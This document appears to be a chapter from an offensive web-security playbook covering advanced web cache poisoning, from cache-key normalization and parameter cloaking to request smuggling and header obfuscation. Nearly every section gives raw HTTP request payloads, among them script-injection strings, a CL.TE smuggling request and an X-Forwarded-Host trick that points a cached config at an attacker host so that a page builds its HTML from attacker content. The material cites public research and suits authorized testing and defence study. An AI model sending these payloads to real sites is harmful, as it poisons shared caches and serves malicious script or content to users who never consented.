# Advanced & Cache-Key Manipulation

When your payload is **keyed**, it normally acts as a cache-buster and poisons only you.
The techniques here make a keyed (or seemingly unexploitable) payload **collide onto a
victim's key**, reach internal caches, drive a client-side sink, or arrive via request
smuggling. Catalog cross-refs in `03`.

---

## A. Cache-key normalization (collide your payload onto victims)

Caches "normalize" the key before lookup; the origin may not, so two *different* requests
produce the *same* key — one you poison with, one the victim sends.

- **Encoding normalization ★.** Cache decodes before keying; victim's browser sends the
  encoded form.
  ```
  you:    GET /x?p="><script>‹poc›</script>
  victim: GET /x?p=%22%3e%3cscript%3e…       → same key → served your poison
  ```
  Default-on for **Azure** and **Imperva**; configurable elsewhere.
- **Case normalization.** Cache lowercases path/host; origin reflects case-sensitively →
  `/Path?P=…` collides with the victim's `/path?p=…`.
- **Path normalization.** `//`, `/%2F`, `/./`, `/index.php/xyz`, `/(A(xyz)/`, trailing
  slash — all can key separately but route to one endpoint (`03` D6). Also hides reflected
  XSS from scanners that only see the cached copy.

## B. Cache parameter cloaking

The cache and origin disagree on **where the query string ends / what a param delimiter
is**, so a param the cache *excludes from the key* is still *read by the origin*.

- **`?` cloaking:** `GET /?example=123?excluded_param=‹payload›` — cache treats the second
  `?` as a delimiter and drops `excluded_param`; the origin reads `example` as the whole
  string including your payload.
- **`;` cloaking (Rails):** `GET /?keyed=abc&excluded=123;keyed=‹payload›`.
- **Use:** smuggle a reflected payload into an entry keyed on a benign URL.

## C. Parameter pollution (first-vs-last precedence)

Duplicate parameter names where the **cache keys on the first** occurrence and the **app
uses the last** (Rails, among others):
```
GET /jsonp?callback=innocentFn&callback=‹payload› HTTP/1.1
cache key → callback=innocentFn        app emits → ‹payload›(…)
```
Override a JSONP callback (→ cached XSS for all) or any last-wins reflected param.

## D. Cache key injection

A keyed header is concatenated **unescaped** into the key. You poison with the payload in
that header; the victim's plain URL reconstructs the identical key string:
```
you:    GET /path?param=123          with   Origin: '-alert(1)-'__
victim: GET /path?param=123__Origin='-alert(1)-'__     → same key → served the poison
```
Works wherever the cache builds its key by naive string concatenation of keyed components
with a delimiter you can forge.

## E. Unkeyed port & non-numeric port

Cache strips the port from `Host` when keying; origin keeps it in generated URLs:
```
GET / HTTP/1.1
Host: ‹TARGET›:1337     → Location: https://‹TARGET›:1337/en ; served to Host without port
```
A **non-numeric** port that the origin reflects unescaped can yield XSS:
`Host: ‹TARGET›:"><script>‹poc›</script>`.

## F. Fat GET & method confusion

Cache keys on the request line; origin reads a **GET body** (`03` C4). Add
`X-HTTP-Method-Override: POST` (unkeyed) to coax body-reading (`03` C5). The same override
header, pointed at a refused method, is CPDoS HMO (`06`).

## G. Fragment / front-end delimiter manipulation

Some caches treat `#` as a key delimiter and normalize around it (Azure). Smuggle a
traversal after the fragment to rewrite the stored key:
```
GET /‹poisoned-path›#/..%2f‹backend-path› HTTP/1.1
```
Fragments are parsed inconsistently across servers/CDNs/frameworks — this is a front-end
delimiter class in *Gotta cache 'em all* (`03` D8/H6).

## H. Back-end / front-end delimiter arbitrary-key poisoning

Combine a **reflecting backend path** with a traversal that only *one* side resolves, so
you control **both** the reflected content and the stored key:
```
# back-end delimiter: origin stops at ; , cache resolves the traversal to the victim key
GET /‹reflecting-path›;%2f%2e%2e%2f‹popular-victim-path› HTTP/1.1
# front-end delimiter (hash): cache cuts at # and keys the poisoned path
GET /‹popular-victim-path›#%2f%2e%2e%2f‹reflecting-path› HTTP/1.1
```
This is how deception discrepancies escalate into **arbitrary web cache poisoning**.

## I. Internal / nested / application caches

- **Internal fragment caches** cache *pieces* of a response (a nav bar, a header block)
  with **no cache key**. A basic `Host`-header injection into a widely reused fragment can
  poison *every page for every user*. Signals: input reflected on pages it was never sent
  to; responses mixing current and *previous* requests' input. **Test only with a domain
  you control.**
- **Nested caches** (app cache behind a CDN): poison the inner cache to make a page a
  redirect, then let the outer CDN cache that redirecting page (`03` H2 — Unity store
  malware chain). Attack the layers in order; each hop may normalize differently.

## J. DOM cache poisoning

Poison a **cacheable resource the client-side code consumes** — a `config.json`, an i18n
bundle, a `data-*` attribute, a JSONP response — whose value flows into a DOM sink:
```
X-Forwarded-Host: ‹YOUR-HOST›   → cached config.json { "apiBase": "//‹YOUR-HOST›" }
→ SPA does fetch(apiBase+'/x').then(r=>r.text()).then(h=>el.innerHTML=h)   → DOM XSS
```
The poison is server-side (cache), the execution client-side. Chain with DOM sinks in
`../xss` (`06-dom-xss.md`) and gadgets in `../prototype-pollution` where a polluted config
is the sink.

## K. Request smuggling → cache (desync chain)

A desync lets you prepend a smuggled request whose response the front-end **caches under a
victim-facing URL** — persistent poisoning without needing an unkeyed input at all:
```
POST / HTTP/1.1
Content-Length: ‹n›
Transfer-Encoding: chunked

0

GET /static/app.js HTTP/1.1
Host: ‹YOUR-HOST›
```
Smuggling also does **cache deception** (smuggle a path so an auth'd response stores under
a cacheable key) and **reflected-XSS delivery** with no click. Full mechanics, classes,
and safety in `../request-smuggling` (`05-advanced-desync.md`, `06-exploitation.md`).

## L. HTTP header obfuscation (slip an unkeyed header past the edge)

When a header is normally stripped/keyed at the edge, obfuscate it so the edge ignores it
but the origin honours it:
- **Case / unusual casing:** `X-Forwarded-HOST:` vs normalized `X-Forwarded-Host:`.
- **Whitespace / line folding:** leading space, tab, or an obsolete folded continuation
  line before the value.
- **Duplicate headers:** send the header twice; edge reads the first, origin the last (or
  vice-versa) — a header-value (H-V) discrepancy.
- **`Forwarded` vs `X-Forwarded-*`:** use the one the edge doesn't normalize.
- **Underscore/dash variants** the origin's CGI layer folds (`X_Forwarded_Host`).
These overlap with request-smuggling header tricks (`../request-smuggling`
`07-waf-and-obfuscation.md`).

---

## Sources

- [PortSwigger Academy — Exploiting cache implementation flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws)
- [PortSwigger — Web Cache Entanglement (Kettle, 2020)](https://portswigger.net/research/web-cache-entanglement)
- [PortSwigger — Gotta cache 'em all (Doyhenard, 2024)](https://portswigger.net/research/gotta-cache-em-all)
- [HackTricks — Cache Poisoning and Cache Deception](https://book.hacktricks.xyz/pentesting-web/cache-deception)
